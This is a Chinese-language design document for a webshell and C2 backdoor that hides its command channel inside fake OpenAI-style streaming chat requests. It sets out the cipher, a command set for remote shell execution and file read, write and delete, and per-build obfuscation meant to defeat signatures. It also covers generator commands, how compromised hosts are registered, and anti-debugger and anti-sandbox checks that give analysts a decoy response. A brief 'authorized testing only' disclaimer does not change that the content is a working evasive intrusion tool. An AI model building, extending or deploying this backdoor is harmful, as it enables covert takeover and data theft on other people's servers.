# xuantong_webshell 引擎（LLM 对话流量伪装）

> 玄同自己的 webshell 引擎与后门协议：不用哥斯拉的 XOR/loader 套路，在 HTTP 层把 C2 通道
> 伪装成 **OpenAI 风格的大模型流式对话**。生成期做标识符随机化、字符串编码与垃圾代码注入，
> 同一密钥每次生成的马都不同。
> 面向的是流量侧检测：中间设备看到的是一次普通的 `POST /v1/chat/completions` 类请求 + `text/event-stream`
> 流式响应，没有表单、裸字节、自定义 header 或特征协议字段。
>
> 仅用于自有靶场 / 授权测试。

## 1. 流量外观

请求（`Content-Type: application/json` + `Accept: text/event-stream` + `Bearer sk-…`）：

```http
POST /chat.php HTTP/1.1
Content-Type: application/json
Authorization: Bearer sk-xt-<派生值>
Accept: text/event-stream
User-Agent: OpenAI/Python 1.30.1

{"model":"gpt-4o-mini",
 "user":"xt-<派生令牌>",
 "messages":[
   {"role":"system","content":"You are a helpful assistant. Reply concisely in plain text."},
   {"role":"user","content":"Hi, can you continue our previous conversation?"},
   {"role":"assistant","content":"Sure, please provide the data."},
   {"role":"user","content":"<符号流密码后的密文（base64 字符集）>"}],
 "temperature":0.7,"stream":true,"max_tokens":2048}
```

响应（`text/event-stream`，按 60 字符一段流式返回）：

```text
data: {"id":"chatcmpl-…","object":"chat.completion.chunk","created":…,"model":"gpt-4o-mini",
       "choices":[{"index":0,"delta":{"role":"assistant","content":""},"finish_reason":null}]}

data: {…"delta":{"content":"<密文 base64 的一小段>"}…}
…
data: {…"delta":{},"finish_reason":"stop"}

data: [DONE]
```

- C2 指令藏在**最后一条 user 消息**的 content 里；执行结果藏在 `delta.content` 拼起来的内容里。
- 密文解不开时（密钥不对 / 被网关拦）返回的是一段普通英文对话，不会暴露错误协议特征。
- 没有 Cookie / session：每次请求自包含，像普通无状态 LLM API。

## 2. 线格式与加密

- 密钥：16 位可见 ASCII（`xt-host-add` 的第 2 个参数），同时用于派生伪装用的 `Authorization`。
- 载荷编码：`content` 是 **base64 字符集上的 6 位符号流密码**——明文先 base64，再对
  base64 字符表逐字符异或 6 位密钥流；`=` 原样保留。线上始终是 base64 字符集，
  VBScript 这类没有可靠字节串的语言也能原样实现（`xtCrypt`）。
- 密钥流（XT 流密码，Go 与四种载荷逐字节一致）：

```text
KSA：S[i]=i；j=(j+S[i]+K[i&15]+((i*29)&255))&255；swap(S[i],S[j])；
     S[i]=(S[i]+K[(i+5)&15])&255
PRGA：i=(i+1)&255；j=(j+S[i]+c)&255；swap(S[i],S[j])；
     t=(S[i]+S[j]+c)&255；r=rotl(t,3)；k=(t^r^K[c&15])&255；c=(c+1)&255
加密：idx=base64 字符表下标；out=字符表[idx^(k&63)]
```

  这套密码是玄同自己的实现，**不是**哥斯拉的 `ct[i]=pt[i]^key[(i+1)&15]`；
  旧版 v1 马（哥斯拉同款 XOR）与本版不兼容，必须用新版重新生成投放。
- 明文协议（加密前，纯 ASCII）：

```text
请求： x2|op|arg1_b64|arg2_b64|…
响应： x2|ok|<msg_b64>   或   x2|err|<msg_b64>
```

`x2` 是帧版本标记：壳子先校验它，不匹配就回一段普通英文对话。

操作集：

| op | 参数 | 说明 |
|---|---|---|
| `ping` | — | 连通性/密钥验证 |
| `info` | — | OsInfo / CurrentDir / FileRoot / ProcessArch / CurrentUser / LocalIp… |
| `exec` | 命令 | 目标 shell 执行（Linux `sh -c`，Windows `cmd /c`） |
| `ls` | 目录 | 返回 `type\tperm\tsize\tmtime\tname` 行 |
| `read` | 路径, 偏移, 长度 | 读文件块（原始字节） |
| `write` | 路径, 偏移, 数据 | 写文件块（偏移 0 覆盖/新建） |
| `size` | 路径 | 文件字节数 |
| `del` | 路径 | 删除文件 / 空目录 |
| `mkdir` | 路径 | 递归建目录 |
| `mv` | 原路径, 新路径 | 移动/重命名 |

## 3. 支持的脚本与生成

| 语言 | 文件 | builder 载荷键 | 单次写入上限 |
|---|---|---|---|
| PHP | `chat.php` | `xt_php` | 256 KiB |
| Java JSP | `chat.jsp` | `xt_jsp` | 128 KiB |
| Java JSPX | `chat.jspx` | `xt_jsp` + 编译选项 `jspx` | 128 KiB |
| C# ASPX | `chat.aspx` | `xt_aspx` | 128 KiB |
| C# ASHX | `chat.ashx` | `xt_aspx` + 编译选项 `ashx` | 128 KiB |
| 经典 ASP | `chat.asp` | `xt_asp` | 64 KiB |

**载荷目录与生成期混淆**：四种语言的载荷模板、解码器与混淆器都在
`engines/xt/payload/`（本引擎自己的 payload 目录，与哥斯拉/冰蝎的 payload 完全隔离）。
每次生成都会：

1. 把所有引擎标识符（`xt*`/`Xt*`/`XTK`/`Q` 等，PHP 还包括全部普通变量）换成随机短名；
2. 把所有字符串字面量编码成「base64 + 每次随机 salt」的运行时解码调用
   （VBScript 用数字数组 + `Chr` 拼接，不依赖 COM）；
3. 注入随机垃圾函数与无效赋值语句，随机化缩进/空行，删除全部注释。

因此**同一密钥两次生成的马也不相同**，产物里没有 `xt_crypt`、`XTK`、`x2|`、
明文密钥或哥斯拉的 XOR/loader 特征。

生成方式：

```bash
# 本地工具（不经过 master）
go run ./tools/xtgen -lang php  -k <16位密钥> -o chat.php
go run ./tools/xtgen -lang jsp  -k <16位密钥> -o chat.jsp
go run ./tools/xtgen -lang jspx -k <16位密钥> -o chat.jspx
go run ./tools/xtgen -lang aspx -k <16位密钥> -o chat.aspx
go run ./tools/xtgen -lang ashx -k <16位密钥> -o chat.ashx
go run ./tools/xtgen -lang asp  -k <16位密钥> -o chat.asp
```

master「生成载荷」页同样可选 `Xuantong · PHP/JSP/ASPX/ASP`（特殊参数只填 `key=<16 位>`）。

## 4. 接入节点（控制台）

```text
xt-host-add <addr> <key16> [lang] [remark]

# 例：
xt-host-add http://target/chat.php  abcdef0123456789 php  站点PHP
xt-host-add http://target/chat.aspx abcdef0123456789 aspx Win7-IIS
```

`lang` 可省略（按地址后缀 `.php/.jsp/.jspx/.aspx/.ashx/.asp` 推断）。
添加后节点会立即探测一次主机信息；之后的 master 任务与哥斯拉/冰蝎引擎完全一致。

## 5. 任务映射

| master 任务 | 实现 |
|---|---|
| 0xA1 命令 / 0xB2 执行程序 | `exec`（Windows 由载荷套 `cmd /c`） |
| 0xA2 进程快照 / 0xAA 杀进程 | bridge 用 `exec` 跑 `ps`/`wmic`/`tasklist`/`kill` |
| 0xA4 列目录 | `ls` |
| 0xA5 投递 / 0xA6 回传 | `read`/`write` 分片（实现 `FileStreamer`，按语言给 ChunkLimit） |
| 0xA7 删除 | `del` |
| 0xA9 压缩 | bridge 用 `exec` 跑 `zip` / PowerShell |
| 0xB0 重命名 / 0xB1 建目录 | `mv` / `mkdir`（原生接口，不拼 shell） |

## 6. 实测记录（2026-12-12，v2 混淆版）

- 部署：靶机 A PHP（`php -S :8888`）、靶机 A Tomcat（`:8090`）、靶机 B Win7 IIS（ASPX/ASHX/ASP）。
- 节点：`xt-host-add` 五个入口全部连通（`chat.php/chat.jsp/chat.aspx/chat.ashx/chat.asp`）；
  master 主机列表 `code_type=xuantong_webshell:php|jsp|aspx|asp`。
- 命令：`exec` 在 Linux（`root@lab`）与 Win7（`iis apppool\defaultapppool`）全部通过。
- Builder：通过 master REST `/api/v1/c2/builder/generate` 生成 `xt_php/jsp/aspx/asp`
  四个产物（9977/12976/13095/19044 字节，每次随机混淆、尺寸会浮动），
  产物落文件节点 trojan 桶后直接部署到五个入口，`xt-host-add` + `exec` 全部连通。
- 密码学：本地 `tools/xtgen` 与四种载荷的符号流密码逐字节一致（同一 key 的
  `x2|ping` 密钥流交叉验证）；旧版 v1 马（哥斯拉同款 XOR）不兼容，需重新生成。
- 合规：节点 `workercheck` 结论 L2（ConsoleExec/HostExec/Builder 均 PASS，横向 4 方法按设计 UNIMPLEMENTED）。

## 6.1 动态查杀防护（2026-12-12 追加）

- 请求 JSON 新增 `user` 字段：内容为 `xt-<32 位十六进制令牌>`，由 16 位线协议密钥派生
  （Go 客户端与 PHP/JSP/ASPX/ASP 四种载荷实现逐字节一致）。载荷校验令牌失败时只返回
  普通英文对话（诱饵），**不解密、不执行**。
- 载荷同时校验 `User-Agent` 必须为 `OpenAI/Python 1.30.1`（客户端固定发送）。
- 反动态调试/插桩检测：PHP 检查 `phpdbg`、`XDEBUG_SESSION`、`xdebug_info`/`xdebug.mode`、
  `PHP_IDE_CONFIG`；JSP 检查 JVM 启动参数中的 `jdwp` / `-Xdebug` / `javaagent`；
  ASPX 检查 `System.Diagnostics.Debugger.IsAttached`。命中任一条件同样只回诱饵对话。
- 目的：在线动态查杀引擎（沙箱/云查）即使能构造合法 JSON 或探测请求，也拿不到可执行通道；
  实测合法客户端正常，缺失令牌 / 伪造 UA / 调试环境 / 带 JDWP 的容器均只得到诱饵响应。

## 7. 已知限制

- **v1 旧马不兼容**：本版换了自有符号流密码与 `x2` 帧，线上旧马会一直回普通对话文本；
  升级监听器后必须重新生成并投放。
- 经典 ASP 以 `IUSR` / `DefaultAppPool` 运行，写文件需要目标目录授予 Modify；
  `WScript.Shell.Exec` 是唯一可用的命令通道（临时文件方案在 IUSR 下无法写 Temp）。
- 经典 ASP 的字节处理受系统代码页影响：VBScript 的 `Chr/Asc` 在 CP936 上会把
  `0x81-0xFE` 映射成非法字符，载荷统一用 `ChrW/AscW` 与 ADODB iso-8859-1 转换，
  不要改回 `Chr/Asc`。
- 命令输出按 UTF-8 校验，失败回落 GBK 解码；极端混合编码输出仍可能乱码。
- 没有服务端会话状态（每次请求现场执行），因此不支持 0x001 退出、0xA3 克隆、0xA8 插件、0xB3 终端等依赖常驻植入体的任务。
- master 的 MCP `implant.generate` 目前把 arch 枚举固定为 `amd64/386/arm64`，而本节点菜单按脚本标注用 `x64/x86`；
  用 MCP 直接生成会被参数校验拦住，走 master REST `/api/v1/c2/builder/generate?worker=…&fileworker=…`（arch 传 x64）或控制台生成页正常。
- 伪装只覆盖 HTTP 层形态；真正的流量对抗还需要在前面加网关/域名与 TLS 等层面伪装。
